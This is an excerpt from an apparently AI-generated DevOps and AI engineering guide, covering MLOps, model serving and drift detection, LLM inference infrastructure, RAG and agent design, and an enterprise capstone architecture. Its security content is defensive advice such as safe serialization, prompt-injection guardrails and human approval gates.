- **Exercises:** (1) Run `python src/train_pipeline.py` twice and prove identical dataset hash & metrics; (2) raise `--min-f1 0.99` and verify promotion gate fails cleanly (`exit 2`); (3) add a `dvc.yaml` stage for feature validation; (4) inspect `dags/nexus_churn_dag.py` Airflow 3 Task SDK syntax.
- **Interview Q&A:**
  1. **Why isn't Git enough for ML versioning?** Git only tracks code; ML requires reproducing exact `(code SHA, dataset hash, hyperparameters, lockfile)` tuples—use **DVC + MLflow**!
  2. **What is training-serving skew and how do you prevent it?** Feature computation diverges between offline Python notebooks and online Java/FastAPI serving. Share one transformation library or Feature Store!
  3. **What is data leakage?** Accidentally exposing future or test-set statistics (e.g., fitting `StandardScaler` on the full dataset before splitting) producing inflated fake offline metrics that collapse in production!
  4. **Airflow 3 vs. Kubeflow?** Airflow 3 (`v3.4.1`) excels at data/SQL/scheduled retraining orchestration across systems; Kubeflow excels at Kubernetes-native distributed GPU training and ML-specific DAGs.
  5. **MLflow 3 model promotion change?** Use mutable **aliases** (`@champion`, `@challenger`) pointing to immutable registered model versions rather than deprecated fixed `Staging`/`Production` stages.

---

<!-- SOURCE: chapters/phase_16_mlops/03_phase16_summary_and_references.md -->

# Phase 16 Summary & Handoff to Phase 17

- **All 20 of 20 topics completed** (`MLflow v3.18.2`, `Airflow v3.4.1`, `PyTorch v2.16.0`, `DVC v3.67.1`, `scikit-learn v1.10.0`, reproducibility, leakage defense, F1 promotion gate).
- **Project 16:** `projects/phase-16-mlops-training/` (live-executed training, evaluation, and registry promotion gate!).
- **Handoff to Phase 17:** **Phase 17 — ML Model Serving, Inference and Monitoring** turns our `@champion` artifact into a containerized **FastAPI inference API** with latency/drift monitoring (`Evidently AI`, Prometheus, PSI data-drift detection, automated retraining triggers)!

Reply **`CONTINUE TO PHASE 17`** when ready.

---

<!-- SOURCE: chapters/phase_17_ml_serving/01_part1_serving_drift_monitoring.md -->

# Phase 17 — ML Model Serving, Inference and Monitoring

> **Verified Phase 17 Baseline (December 2026):**  
> **FastAPI:** **`0.168.x`** | **KServe:** **`v0.17`** (`LLMInferenceService` CRD + KV-cache-aware routing!) | **BentoML:** active | **TorchServe:** **ARCHIVED / DEPRECATED (Aug 7, 2025!)** → use **Triton / LitServe / Ray Serve / KServe / BentoML** | **Evidently AI:** active (`evidently.future` APIs)  
> **Companion Project:** `projects/phase-17-ml-serving/`

---

## 17.1 Serialization, Serving Patterns & GPU Inference (Topics 1–10)

- **Safe Serialization:** **Prefer `safetensors` and `ONNX`** over Python `pickle`/`joblib`! Untrusted `pickle.load()` executes **arbitrary Python code (RCE)**! Always verify SHA-256 digests before loading model artifacts.
- **Real-Time vs. Batch Inference:**
  - **Real-time REST/gRPC** (FastAPI, BentoML, KServe): low latency (`< 50ms`), HPA autoscaling on req/s or GPU utilization, shadow/canary deploys.
  - **Batch inference** (Airflow 3 / Spark / Ray): offline nightly scoring written to DB/S3 (far cheaper when sub-second freshness isn't needed!).
- **Serving Frameworks (2026 Landscape):**
  - **FastAPI (`0.168.x`):** lightweight custom Python APIs, glue, small tabular/embedding services.
  - **BentoML:** packaging multi-model pipelines + dynamic batching (works with vLLM/Triton/TensorRT-LLM).
  - **KServe `v0.17` (Kubernetes):** standardized `InferenceService` + GenAI-first **`LLMInferenceService` CRD** (disaggregated prefill-decode, KV-cache-aware routing, scale-to-zero!).
  - **TorchServe (RETIRED Aug 7, 2025!):** archived read-only by PyTorch—**do NOT start new projects on TorchServe**; migrate existing ones to **NVIDIA Triton**, **LitServe**, or **Ray Serve**!

## 17.2 Drift Detection, Evidently AI, Prometheus & Retraining Triggers (Topics 11–20)

```mermaid
flowchart LR
    REQ["Inference Requests"] --> API["FastAPI / KServe v0.17 (@champion)"]
    API --> PROM["Prometheus v3.17 (/metrics: latency, error, pred_dist)"]
    API --> LOG["Feature & Prediction Logs (S3 / Loki)"]
    LOG --> DRIFT["Drift Monitor (Evidently AI / PSI / KS Test)"]
    DRIFT -- "PSI >= 0.25 -> Data Drift!" --> RETR["Trigger Airflow 3 Retrain DAG (Phase 16!)"]
    RETR --> GATE["Eval Gate -> Promote @challenger -> @champion"]
```

- **Data Drift (Covariate Shift):** input feature distribution `P(X)` shifts (e.g., new user region or broken upstream sensor). Measured via **PSI (Population Stability Index)**: `< 0.10` stable, `0.10–0.25` moderate shift (warn), **`>= 0.25` significant drift (investigate/retrain!)** — also KS-test / Evidently AI.
- **Concept Drift:** relationship `P(Y|X)` changes even if inputs look identical (e.g., fraudsters change tactics!). Requires **delayed ground-truth labels** + rolling Precision/Recall/F1 tracking!
- **Automated Retraining Rule:** **Never auto-deploy retrained models straight to prod blindly!** Drift triggers the Phase 16 Airflow DAG → produces `@challenger` → passes eval + shadow test → promotes to `@champion`!

---

<!-- SOURCE: chapters/phase_17_ml_serving/02_project_exercises_interviews.md -->

# Phase 17 (Part 2) — Project 17, Exercises & Interview Prep

## 17.3 Project 17: ML Inference & Drift Platform (`projects/phase-17-ml-serving/`)
- `src/serving.py`: loads Phase 16's `@champion` JSON artifact, computes calibrated churn probability, computes **Population Stability Index (PSI)** comparing baseline vs live feature windows, detects drift (`< 0.10` none, `0.10–0.25` warn, `>= 0.25` trigger retrain!), exposes Prometheus text-format metrics (`nexus_ml_predictions_total`, `nexus_ml_drift_psi`), and serves HTTP endpoints (`/predict`, `/metrics`, `/healthz`).
- `src/fastapi_app.py`: production **FastAPI `0.168.x`** wrapper pattern using lifespan loading and Pydantic validation.
- `tests/test_ml_serving.py`: trains a real Phase 16 `@champion` model into a temp dir, runs `/predict` + `/metrics` live over loopback HTTP, and proves PSI stays `< 0.10` on baseline traffic vs `>= 0.25` (retraining trigger!) on drifted traffic!

## 17.4 Exercises & Interview Prep (Sections H & I)
- **Exercises:** (1) Run `python -m unittest discover -s projects/phase-17-ml-serving/tests -v`; (2) inspect Prometheus `/metrics` output; (3) replace JSON weights with an exported **ONNX** model using `onnxruntime`; (4) wire PSI `>= 0.25` webhook to Phase 16 Airflow 3 API trigger; (5) write a KServe `v0.17` `InferenceService` manifest.
- **Interview Q&A:**
  1. **Why avoid `pickle` for model serving?** Arbitrary code execution on `pickle.load()` — use `safetensors` or `ONNX` plus SHA-256 verification!
  2. **Data drift vs. Concept drift?** Data drift changes input distribution `P(X)` (detectable immediately without labels via PSI/KS/Evidently); concept drift changes target mapping `P(Y|X)` (needs delayed ground-truth labels!).
  3. **What is the status of TorchServe?** Archived/deprecated read-only by PyTorch on **Aug 7, 2025** — choose **NVIDIA Triton, LitServe, Ray Serve, BentoML, or KServe `v0.17`**.
  4. **Why shouldn't drift auto-promote a retrained model straight to prod?** A broken upstream data pipeline causes drift too—auto-promoting a model trained on garbage data amplifies outages! Always pass eval + shadow/canary gates first.

---

<!-- SOURCE: chapters/phase_17_ml_serving/03_phase17_summary_and_references.md -->

# Phase 17 Summary & Handoff to Phase 18 (LLMOps!)

- **All 20 of 20 topics completed (`17/20`)!** (`FastAPI 0.168`, `KServe v0.17`, `BentoML`, **TorchServe retirement Aug 2025**, `Evidently AI`, safe serialization, PSI drift, Prometheus `/metrics`, retraining gates).
- **Project 17:** `projects/phase-17-ml-serving/` (end-to-end tested against Phase 16's live trained `@champion` artifact!).
- **Handoff to Phase 18:** **Phase 18 — LLMOps and Generative AI Infrastructure** covers hosted vs local models, Ollama, Hugging Face, **vLLM**, GPU VRAM/KV-cache math, quantization, continuous batching, TTFT/TPS latency, LiteLLM/model routing, rate limiting (tokens/min!), and inference FinOps!

Reply **`CONTINUE TO PHASE 18`** when ready.

---

<!-- SOURCE: chapters/phase_18_llmops/01_part1_llmops_vllm_gpu_finops.md -->

# Phase 18 — LLMOps and Generative AI Infrastructure

> **Verified Phase 18 Baseline (December 2026):**  
> **vLLM:** **`v0.35.0`** (Python 3.14, CUDA 13.2.1, ROCm 10.1) | **Ollama:** **`v0.40.25`** (local dev) | **LiteLLM:** **`v1.108.35 LTS`** / **`v1.114.2`** *(must stay patched `>= 1.108.33` / `1.114.1` for Dec 2026 gateway auth fixes!)*  
> **Companion Project:** `projects/phase-18-llmops-gateway/`

---

## 18.1 Hosted vs. Self-Hosted & Serving Engines (Topics 1–7)

- **Hosted APIs** (Bedrock, Vertex, OpenAI, Anthropic): zero GPU ops, elastic scale, frontier reasoning models—watch **data residency, rate limits, and per-token spend at high QPS**.
- **Self-Hosted Open-Weight Models** (Hugging Face `safetensors` served via **vLLM `v0.35.0`**, **Ollama `v0.40.25`** for dev, or **KServe `v0.17` `LLMInferenceService`**): predictable fixed GPU cost at sustained load, full VPC data privacy, fine-tuned/quantized control!

```mermaid
flowchart LR
    APP["Apps / Agents"] --> GW["AI API Gateway (LiteLLM v1.108 LTS / Envoy AI GW: Auth, TPM Rate Limit, Routing, Cost)"]
    GW -- "Simple / Cheap Tier" --> V1["vLLM v0.35.0 (INT4/FP8 Small Model, GPU Pool)"]
    GW -- "Hard / Fallback Tier" --> API["Hosted Frontier Model (Bedrock / OpenAI / Anthropic)"]
    GW --> MET["Prometheus v3.17 (TTFT, TPOT, Tokens/s, $/tenant)"]
```

## 18.2 GPU VRAM Math, Quantization, Continuous Batching & KV Cache (Topics 8–16)

- **Two Inference Phases:**
  1. **Prefill** (compute-bound): processes prompt tokens in parallel → determines **TTFT** (*Time To First Token*).
  2. **Decode** (memory-bandwidth-bound): generates 1 token at a time using **KV cache** → determines **TPOT / ITL** (*Time Per Output Token*).
- **VRAM Sizing Rule of Thumb:** `Total VRAM ≈ Weight Bytes + KV Cache + CUDA/Activation Overhead (~15–20%)`.
  - **FP16/BF16:** `2 bytes/param` (70B model ≈ **140 GB** weights alone!)
  - **FP8:** `1 byte/param` (70B ≈ **70 GB**)
  - **INT4 (AWQ/GPTQ):** `0.5 bytes/param` (70B ≈ **35 GB** — fits 1× 80 GB GPU with generous KV cache!)
- **PagedAttention & Continuous Batching (vLLM):** Stores KV cache in non-contiguous paged memory blocks (zero fragmentation waste!) and dynamically inserts/evicts requests at **every decode iteration** rather than waiting for the longest sequence in a static batch!

## 18.3 Routing, Rate Limiting, Monitoring & Cost Optimization (Topics 17–22)

1. **Rate limit by TOKENS per minute (TPM)**, not just requests/sec — one 100k-token RAG prompt consumes 100× the GPU compute of a short chat message!
2. **Tiered Model Routing:** route classification/extraction to small fast models (or local vLLM) and reserve frontier models for complex synthesis.
3. **Prompt Prefix Caching:** keep static system prompts first so repeated prefixes reuse KV cache (cutting TTFT & input cost dramatically!).
4. **Always pin gateway patches** (e.g., LiteLLM Dec 2026 auth-bypass patches!) and stream with `proxy_buffering off;` (Phase 02!).

---

<!-- SOURCE: chapters/phase_18_llmops/02_project_exercises_interviews.md -->

# Phase 18 (Part 2) — Project 18, Exercises & Interview Prep

## 18.4 Project 18: Scalable LLM Gateway & Cost Tracker (`projects/phase-18-llmops-gateway/`)
- `src/llm_gateway.py`: implements **VRAM/KV-cache estimator**, **token-bucket TPM rate limiter** per tenant (`429` on burst exhaustion!), **tiered model router** (`simple` → local quantized vLLM, `complex` → hosted frontier model with automatic cost calc), and **Prometheus `/metrics`** exposition (`nexus_llm_tokens_total`, `nexus_llm_cost_usd_total`, `nexus_llm_rate_limited_total`).
- `k8s/vllm-deployment.yaml`: GPU-tainted K8s Deployment pinning **`vllm/vllm-openai:v0.35.0`**, `/dev/shm` sizing (`emptyDir: medium: Memory`), `nvidia.com/gpu: 1`, and readiness probe!

## 18.5 Exercises & Interview Prep (Sections H & I)
- **Exercises:** (1) Run `python -m unittest discover -s projects/phase-18-llmops-gateway/tests -v`; (2) estimate VRAM for a 70B model in `BF16` vs `FP8` vs `INT4` at 32k context; (3) test TPM rate-limit exhaustion returning `rate_limited=True`; (4) explain why `/dev/shm` must be enlarged in GPU containers; (5) review LiteLLM Dec 2026 virtual-key security advisory.
- **Interview Q&A:**
  1. **TTFT vs. TPOT?** TTFT = prefill latency until first streamed token (compute-bound); TPOT = decode time per subsequent token (memory-bandwidth-bound).
  2. **How does PagedAttention (vLLM) boost throughput?** Allocates KV cache in virtualized fixed-size pages like OS virtual memory, eliminating contiguous pre-allocation waste and enabling higher concurrent batch sizes!
  3. **Why rate-limit LLMs by TPM instead of RPS?** Prompt lengths vary by 1,000×; RPS lets a single tenant saturate every GPU with huge-context requests.
  4. **How do you cut LLM inference cost by 50–80%?** Tiered routing (small vs frontier), prompt prefix caching, quantization (`FP8`/`INT4`), `max_tokens` caps, self-hosting vLLM at steady high utilization, and batch APIs for offline workloads!
  5. **What Kubernetes gotcha crashes PyTorch/vLLM pods despite free RAM?** Default `64 MB` **`/dev/shm`** shared memory! Mount an `emptyDir` with `medium: Memory`.

---

<!-- SOURCE: chapters/phase_18_llmops/03_phase18_summary_and_references.md -->

# Phase 18 Summary & Handoff to Phase 19 (RAG & AgentOps!)

- **All 22 of 22 topics completed (`18/20`)!** (`vLLM v0.35.0`, `Ollama v0.40.25`, `LiteLLM v1.108.35 LTS`, VRAM/KV-cache math, quantization, continuous batching, TTFT/TPOT, TPM rate limiting, FinOps).
- **Project 18:** `projects/phase-18-llmops-gateway/`.
- **Handoff to Phase 19:** **Phase 19 — RAG Systems, AI Agents and AgentOps** builds hybrid vector+BM25 retrieval (Qdrant/pgvector/Redis), reranking, multi-agent orchestration (LangGraph/Spring AI/Temporal/OpenAI Agents SDK), Langfuse tracing, and **prompt-injection security**!

Reply **`CONTINUE TO PHASE 19`** when ready.

---

<!-- SOURCE: chapters/phase_19_rag_agents/01_part1_rag_agents_agentops.md -->

# Phase 19 — RAG Systems, AI Agents and AgentOps

> **Verified Phase 19 Baseline (December 2026):**  
> **Vector DBs:** **Qdrant `v1.20.4`** (native BM25 + TurboQuant) | **pgvector `v1.0.0`** (HNSW iterative scans!) | **Redis 8**  
> **Orchestration:** **Spring AI `2.1.1`** (Spring Boot `4.2.1`, HITL confirmations!) | **LangGraph `1.3.6`** / LangChain `v1.7.0` | **OpenAI Agents SDK** | **Temporal `v1.33.0`** (durable execution!)  
> **Tracing:** **Langfuse `v4`** Server / Python SDK `v5` (OTel-native tracing!)  
> **Companion Project:** `projects/phase-19-rag-agents/`

---

## 19.1 Production RAG Engineering (Topics 1–13)

```mermaid
flowchart LR
    DOC["Docs / PDFs / Runbooks"] --> ING["Ingestion Pipeline (Kafka / Workers, Dedup + ACL Metadata!)"]
    ING --> CHK["Chunking (Semantic / Recursive, Overlap ~10-15%)"]
    CHK --> EMB["Embeddings + Vector DB (Qdrant v1.20 / pgvector v1.0 / Redis)"]
    Q["User Query (+ Tenant ACL Filter!)"] --> HYB["Hybrid Search: Dense Cosine + BM25 Lexical -> RRF Fusion"]
    HYB --> RR["Cross-Encoder Reranker (Top-20 -> Top-5)"]
    RR --> LLM["vLLM / Hosted Model (Grounded Answer + Citations!)"]
    LLM --> EVAL["RAG Eval (Recall@K, MRR, Faithfulness)"]
```

- **Vector DB Selection:** **pgvector `v1.0.0`** when you already run PostgreSQL (ACID + joins + tenant ACLs in one DB!); **Qdrant `v1.20.4`** when scaling multi-million-vector filtered hybrid BM25+dense search with TurboQuant compression; **Redis** for ultra-low-latency semantic caching & short-term agent memory.
- **Hybrid Search + Reranking:** Dense vectors miss exact SKUs/error codes (`ORA-01017`, `ERR_CONNECTION_REFUSED`); BM25 misses synonyms. **Reciprocal Rank Fusion (RRF)** combines both rankings cleanly (`score = sum(1 / (k + rank))`), then a **reranker** trims Top-20 → Top-5 for precision!
- **Multi-Tenant Security:** **ALWAYS enforce `tenant_id` & ACL metadata filters inside the retrieval query itself** — never filter unauthorized chunks *after* stuffing them into the LLM context!

## 19.2 AI Agent Engineering & Production AgentOps (Topics 14–30)

```mermaid
flowchart TB
    USR["User Task"] --> GRD["Input Guardrail (Prompt-Injection + PII Screen)"]
    GRD --> ORC["Agent Orchestrator (LangGraph 1.3.6 / Spring AI 2.1.1 / Temporal 1.33.0)"]
    ORC --> MEM[("Durable State & Memory (Postgres / Redis)")]
    ORC --> TL["Scoped Tool Calls (Read-Only vs Approval-Gated!)"]
    TL -- "High-Risk Action (delete/refund/deploy)" --> HITL["Human-in-the-Loop Approval Gate!"]
    ORC --> LF["Langfuse v4 (OTel Execution Traces, Token Cost, Latency, Evals)"]
```

- **Durable Execution (Temporal `v1.33.0` + Queues RabbitMQ/Kafka):** Long-running multi-step agents fail midway on LLM `504`s or pod restarts. Durable workflows checkpoint every tool step, retry idempotently with timeouts, and survive crashes without double-charging!
- **Prompt Injection Defense (Top Agent Security Risk!):**
  1. Treat **retrieved RAG chunks, emails, and web pages as UNTRUSTED DATA** — never blindly concatenate them as system instructions!
  2. **Least-privilege tools:** separate read tools from write/destructive tools; require **HITL confirmation** (`Spring AI 2.1.1` / LangGraph interrupts!) before refunds, emails, or infra mutations.
  3. **Hard budgets:** cap `max_steps`, wall-clock timeout, and **max USD/tokens per run** so looping agents never burn `$1,000` overnight!
- **Observability & Evals (`Langfuse v4`):** Trace every span (retrieval latency, tool args/results, token count, USD cost, user feedback) via **OpenTelemetry** (unifying Phase 14's stack!).

---

<!-- SOURCE: chapters/phase_19_rag_agents/02_project_exercises_interviews.md -->

# Phase 19 (Part 2) — Project 19, Exercises & Interview Prep

## 19.3 Project 19: Guarded Multi-Agent Hybrid RAG Platform (`projects/phase-19-rag-agents/`)
- `src/rag_agent_platform.py`: executable zero-dep platform combining:
  1. **Overlapping chunker** + deterministic bag-of-n-grams/hash vector embeddings.
  2. **Tenant-ACL-filtered Hybrid Retrieval** (BM25-style lexical + dense cosine similarity fused via **Reciprocal Rank Fusion `RRF`**!).
  3. **Prompt-injection guardrail** rejecting instruction-override payloads inside user queries *and* poisoned RAG documents!
  4. **Multi-agent orchestrator** (`retriever_agent` → `synthesizer_agent` → optional `action_agent`) enforcing **`max_steps`**, **per-run budget cap**, **HITL confirmation** for destructive tools, and **Langfuse-shaped execution trace spans**!
- `tests/test_rag_agents.py`: verifies tenant ACL isolation, prompt-injection blocking on both queries and poisoned RAG chunks, HITL approval gating for `prod_deploy`, and `BLOCKED` trace span emission (3 unit tests; offline zero-dependency simulation using deterministic hash embeddings).

## 19.4 Exercises & Interview Prep (Sections H & I)
- **Exercises:** (1) Run `python -m unittest discover -s projects/phase-19-rag-agents/tests -v`; (2) add a second tenant `"globex"` and prove zero cross-tenant chunk leakage; (3) swap hash embeddings for real dense embeddings + **Qdrant `v1.20.4`** or **pgvector `v1.0.0`**; (4) wire **Langfuse `v4`** OTel exporter endpoint into Phase 14's collector!
- **Interview Q&A:**
  1. **Why hybrid search + RRF over pure vector search?** Vector similarity misses exact error codes, IDs, and acronyms; BM25 misses semantic synonyms. RRF fuses both ranks without brittle score normalization!
  2. **Qdrant vs. pgvector `v1.0`?** pgvector fits existing PostgreSQL stacks needing strict transactional ACL joins; Qdrant excels at high-scale filtered vector/BM25 search with TurboQuant memory savings.
  3. **What is indirect prompt injection?** Malicious instructions hidden inside a *retrieved PDF/webpage/email* hijacking an agent's tool calls! Defend with data/instruction separation, scoped least-privilege tools, HITL approval gates, and output validation.
  4. **Why Temporal `v1.33` for production agents?** Checkpoints each step durably so crashes, timeouts, or 3-hour HITL approvals resume cleanly without re-executing non-idempotent side effects!
  5. **How do you stop runaway agent spend?** Hard `max_steps`, wall-clock timeout, per-run token/USD budget cap, and LLM gateway TPM limits (Phase 18!).

---

<!-- SOURCE: chapters/phase_19_rag_agents/03_phase19_summary_and_references.md -->

# Phase 19 Summary & Handoff to Final Capstone (Phase 20!)

- **All 30 of 30 topics completed (`19/20`)!** (`Qdrant v1.20.4`, `pgvector v1.0.0`, `Spring AI 2.1.1`, `LangGraph 1.3.6`, `Temporal v1.33.0`, `Langfuse v4`, hybrid RRF RAG, HITL, prompt-injection defense, bounded multi-agent tracing).
- **Project 19:** `projects/phase-19-rag-agents/` (3/3 offline unit tests passing; swap hash embeddings for real embeddings + Qdrant/pgvector and Langfuse OTel collector in production).
- **FINAL STEP — Phase 20:** Enterprise Production Engineering Capstone (**integrating all 19 phases!**) + **Glossary/Index audit** + **compiling the single final consolidated PDF: `Modern_DevOps_Software_AI_Engineering_Complete_Guide.pdf`!**

Reply **`CONTINUE TO PHASE 20`** when ready to complete the book and build the final PDF!

---

<!-- SOURCE: chapters/phase_20_capstone/01_part1_unified_architecture.md -->

# Phase 20 — Enterprise Production Engineering and Final Capstone

> **Verified Phase 20 Capstone Baseline (December 2026 — All 20 Phases Consolidated):**  
> **Application:** Java `25 LTS` + Spring Boot `4.2.1` | Python `3.14`/`3.13` + FastAPI `0.168.x` | React/Angular | Kubernetes Gateway API  
> **Data & Messaging:** PostgreSQL `18` | Redis `8.2` / Valkey | Apache Kafka `4.2.0` (KRaft) | Amazon S3 | Qdrant `v1.20.4` & `pgvector v1.0.0`  
> **AI & AgentOps:** MLflow `v3.18.2` | Airflow `v3.4.1` | KServe `v0.17` | `vLLM v0.35.0` | LiteLLM `v1.108.35 LTS` | Spring AI `2.1.1` | LangGraph `1.3.6` | Temporal `v1.33.0` | Langfuse `v4`  
> **DevOps & Platform:** Git `2.98` | GitHub Actions (`checkout@v7`) | Jenkins `2.580.3` | Maven `3.9.16`/`3.10.3` | Docker `v29+` | Terraform `>=1.10` (AWS Provider `~>6.0`) | Ansible `2.22` | EKS `1.37` / K8s `v1.38` | Helm `4` | Argo CD `v3.6.7`  
> **Observability & Security:** Prometheus `v3.17.0` | Grafana `v13.4.1` | Loki `v3.7.11` | OpenSearch/ELK | OTel `v0.167.0` | Vault `v2.2.3` / OpenBao `v2.7.4` | Trivy `v0.77.0` | Cosign `v3.1.7` | Kyverno `v1.20.0`  
> **Capstone Project:** `projects/phase-20-enterprise-capstone/`

---

## 20.1 Unifying All 7 Layers: The NexusFlow Enterprise AI Platform

Phases 01–19 built every layer of a modern enterprise software and AI organization independently. **Phase 20** integrates them into a single coherent production platform—**NexusFlow**—capable of building, deploying, securing, scaling, observing, and operating **conventional microservices, classical ML models, LLM gateways, hybrid RAG pipelines, and durable multi-agent workflows** under one shared set of SRE, security, and FinOps contracts.

```mermaid
flowchart TB
    USR["External Users & Enterprise API Clients"] --> EDGE["Route 53 + AWS WAF + CloudFront / ALB"]
    EDGE --> GW["Kubernetes Gateway API (Envoy / HTTPRoute, TLS 1.3)"]

    subgraph APP["Application Layer (EKS 1.37 / Helm 4 / PSS Restricted)"]
        UI["React / Angular Web UI"]
        SB["Java 25 / Spring Boot 4.2.1 Microservices (Order, Billing, Auth)"]
        AIAPI["Python / FastAPI 0.168.x AI Orchestrator"]
        AG["Agent Workers (LangGraph 1.3.6 / Spring AI 2.1.1 / Temporal 1.33.0)"]
    end

    GW --> UI
    GW --> SB
    GW --> AIAPI
    AIAPI --> AG

    subgraph DATA["Data & Event Layer (Multi-AZ Encrypted)"]
        PG[("PostgreSQL 18 Multi-AZ + pgvector 1.0")]
        RD[("Redis 8.2 / Valkey Cluster")]
        KF["Apache Kafka 4.2.0 KRaft"]
        QD[("Qdrant v1.20.4 Vector DB")]
        S3[("Amazon S3 (Artifacts, DVC, Models, Backups)")]
    end

    SB --> PG
    SB --> RD
    SB --> KF
    AIAPI --> RD
    AG --> QD
    AG --> PG
    KF --> AG

    subgraph AI["AI, ML & LLM Layer (GPU Node Pools via Karpenter)"]
        MLR["MLflow v3.18.2 Registry (@champion) + Airflow v3.4.1"]
        MLS["ML Inference Service (KServe v0.17 / FastAPI + Drift PSI)"]
        LGW["LiteLLM v1.108.35 LTS Gateway (TPM, Routing, Cost Caps)"]
        VLLM["vLLM v0.35.0 (PagedAttention, FP8, Continuous Batching)"]
    end

    AIAPI --> MLS
    AIAPI --> LGW
    AG --> LGW
    LGW --> VLLM
    MLR --> MLS
    MLR --> S3

    subgraph OBS["Observability Layer"]
        OTEL["OTel Collector v0.167.0"]
        PROM["Prometheus v3.17.0 + Alertmanager"]
        LOKI["Loki v3.7.11 / OpenSearch (ELK)"]
        GRAF["Grafana v13.4.1 (SLO & FinOps Dashboards)"]
        LF["Langfuse v4 (Agent/RAG Traces & Evals)"]
    end

    APP -. "OTLP" .-> OTEL
    AI -. "OTLP /metrics" .-> OTEL
    OTEL --> PROM
    OTEL --> LOKI
    OTEL --> LF
    PROM --> GRAF
    LOKI --> GRAF

    subgraph SEC["Security & Policy Layer"]
        VB["Vault v2.2.3 / OpenBao v2.7.4 + ESO"]
        KYV["Kyverno v1.20.0 CEL ValidatingPolicy"]
        IAM["AWS IAM + EKS Pod Identity + KMS"]
    end

    SEC -. "Enforce & Inject" .-> APP
    SEC -. "Enforce & Inject" .-> AI
```

### Component Responsibilities & Communication Contracts

| Layer | Core Components | Key Protocol / Contract | Primary Source Phases |
| :--- | :--- | :--- | :--- |
| **OS & Edge** | Ubuntu `26.04`/`24.04` LTS, Nginx `1.30`, TLS `1.3` (`OpenSSL 3.5`), AWS WAF/ALB | HTTPS/TLS 1.3, HTTP/2/3, SSE (`proxy_buffering off`) | P01, P02, P05, P11 |
| **Application** | React/Angular UI, Spring Boot `4.2.1` (Java `25`), FastAPI `0.168.x` | REST/JSON, OpenAPI, W3C `traceparent` headers | P02, P06, P09, P12 |
| **Data & Events** | PostgreSQL `18`, Redis `8.2`/Valkey, Kafka `4.2` KRaft, S3, Qdrant `v1.20` / `pgvector 1.0` | TLS JDBC/SQL, RESP3, Kafka binary, S3 Gateway Endpoint, gRPC | P09, P11, P16, P19 |
| **AI Platform** | Airflow `v3.4`, MLflow `v3.18`, KServe `v0.17`, `vLLM v0.35`, LiteLLM, LangGraph/Spring AI, Temporal `v1.33` | OpenAI-compatible HTTP/SSE, `@champion` alias, RRF ACL filter, HITL gate | P16, P17, P18, P19 |
| **Delivery & IaC** | Git `2.98`, GitHub Actions (`checkout@v7`), Jenkins `2.580`, Maven, Docker `v29`, Terraform `>=1.10`, Helm `4`, Argo CD `v3.6` | OIDC keyless STS, SLSA/Cosign attestations, S3 `.tflock`, pull-based GitOps | P03, P04, P06–P10, P12–P13 |
| **Observability** | OTel `v0.167`, Prometheus `v3.17`, Grafana `v13.4`, Loki `v3.7`, ELK/OpenSearch, Langfuse `v4` | OTLP/gRPC, PromQL, structured JSON logs, trace correlation | P14, P17, P18, P19 |
| **Security** | IAM, EKS Pod Identity, KMS, Vault `v2.2`/OpenBao `v2.7`, ESO, Trivy `v0.77`, Cosign `v3.1`, Kyverno `v1.20` | Zero static keys, signed SBOMs, CEL admission deny, tenant ACLs | P01, P07, P11, P12, P15, P19 |

> [!NOTE]
> **Loki vs. ELK (OpenSearch) in Production:** NexusFlow defaults to **Loki `v3.7.11`** for cost-efficient label-indexed Kubernetes log retention, while enterprise compliance teams needing full-text arbitrary regex analytics, long-term SIEM correlation, or legacy Lucene queries add **OpenSearch / ELK** fed from the same **OTel Collector `v0.167.0`** pipeline—avoiding dual logging agents on application nodes.

---

## 20.2 End-to-End Request, RAG, ML, and Agent Sequence Flow

Understanding how a single user request traverses **every** layer simultaneously is essential for diagnosing latency, cost, and partial failures at 03:00.

```mermaid
sequenceDiagram
    autonumber
    actor User
    participant GW as "Gateway API (TLS 1.3)"
    participant SB as "Spring Boot Order/API"
    participant AI as "FastAPI AI Orchestrator"
    participant GRD as "Input Guardrail"
    participant VDB as "Qdrant v1.20 / pgvector"
    participant LLM as "LiteLLM -> vLLM v0.35"
    participant TMP as "Temporal v1.33 Worker"
    participant OTL as "OTel -> Prom + Langfuse v4"

    User->>GW: "POST /api/v1/assistant/resolve (JWT, tenant_id)"
    GW->>SB: "Forward + W3C traceparent"
    SB->>SB: "Validate JWT, rate limit, fetch order state (PG18/Redis)"
    SB->>AI: "Invoke resolve request + tenant ACL claims"
    AI->>GRD: "Screen prompt injection & PII"
    alt "Prompt Injection Detected"
        GRD-->>AI: "BLOCKED (400)"
        AI->>OTL: "Emit blocked span + security metric"
        AI-->>User: "Safe refusal message"
    else "Safe Request"
        AI->>VDB: "Hybrid BM25+Dense RRF query (filtered by tenant_id)"
        VDB-->>AI: "Top-5 safe reranked chunks"
        AI->>LLM: "Chat completion (model route + TPM check + budget cap)"
        LLM-->>AI: "Grounded response + citations + token usage"
        opt "High-Risk Tool Action (refund / prod_deploy)"
            AI->>TMP: "Start durable workflow (HITL pause)"
            TMP-->>AI: "AWAITING_APPROVAL ticket"
        end
        AI->>OTL: "Export spans, TTFT/TPOT, USD cost, PSI & SLO metrics"
        AI-->>SB: "Structured JSON + trace_id"
        SB-->>User: "200 OK (answer, citations, workflow_id)"
    end
```

---

## 20.3 Zero-Trust Software & AI Supply-Chain Delivery Loop

```mermaid
flowchart LR
    DEV["Developer PR (Git 2.98 + Rulesets + Push Protection)"] --> CI["GitHub Actions (checkout@v7) / Jenkins 2.580"]
    CI --> TEST["Unit + Integration + Testcontainers + ML/RAG Evals"]
    TEST --> SEC["SAST (CodeQL) + SCA/Image (Trivy v0.77) + Checkov"]
    SEC --> ART["BuildKit Multi-Stage + SBOM (CycloneDX) + Cosign v3.1"]
    ART --> REG["Amazon ECR + MLflow v3.18 (@challenger -> @champion)"]
    REG --> GITOPS["Git Config Repo PR (Helm 4 / Kustomize Values)"]
    GITOPS --> ARGO["Argo CD v3.6.7 (--server-side Sync)"]
    ARGO --> KYV["Kyverno v1.20 CEL Admission (Verify Signature + PSS)"]
    KYV --> ROLL["Argo Rollouts Canary (PromQL SLO Metric Gate)"]
    ROLL -- "Burn Rate Spike" --> RB["Automated Instant Rollback"]
    ROLL -- "SLO Healthy" --> PROD["Production EKS 1.37 Fleet"]
```

**Why this separation holds under enterprise audits:**
- **CI never holds broad cluster-admin kubeconfigs** (Phase 07/13): CI builds, signs, and proposes a Git commit; **Argo CD `v3.6.7`** pulls verified manifests inside the cluster.
- **Immutable provenance:** Every container carries a **CycloneDX/SPDX SBOM** and **Cosign `v3.1.7`** signature verified at admission time by **Kyverno `v1.20.0`** before a pod can schedule.
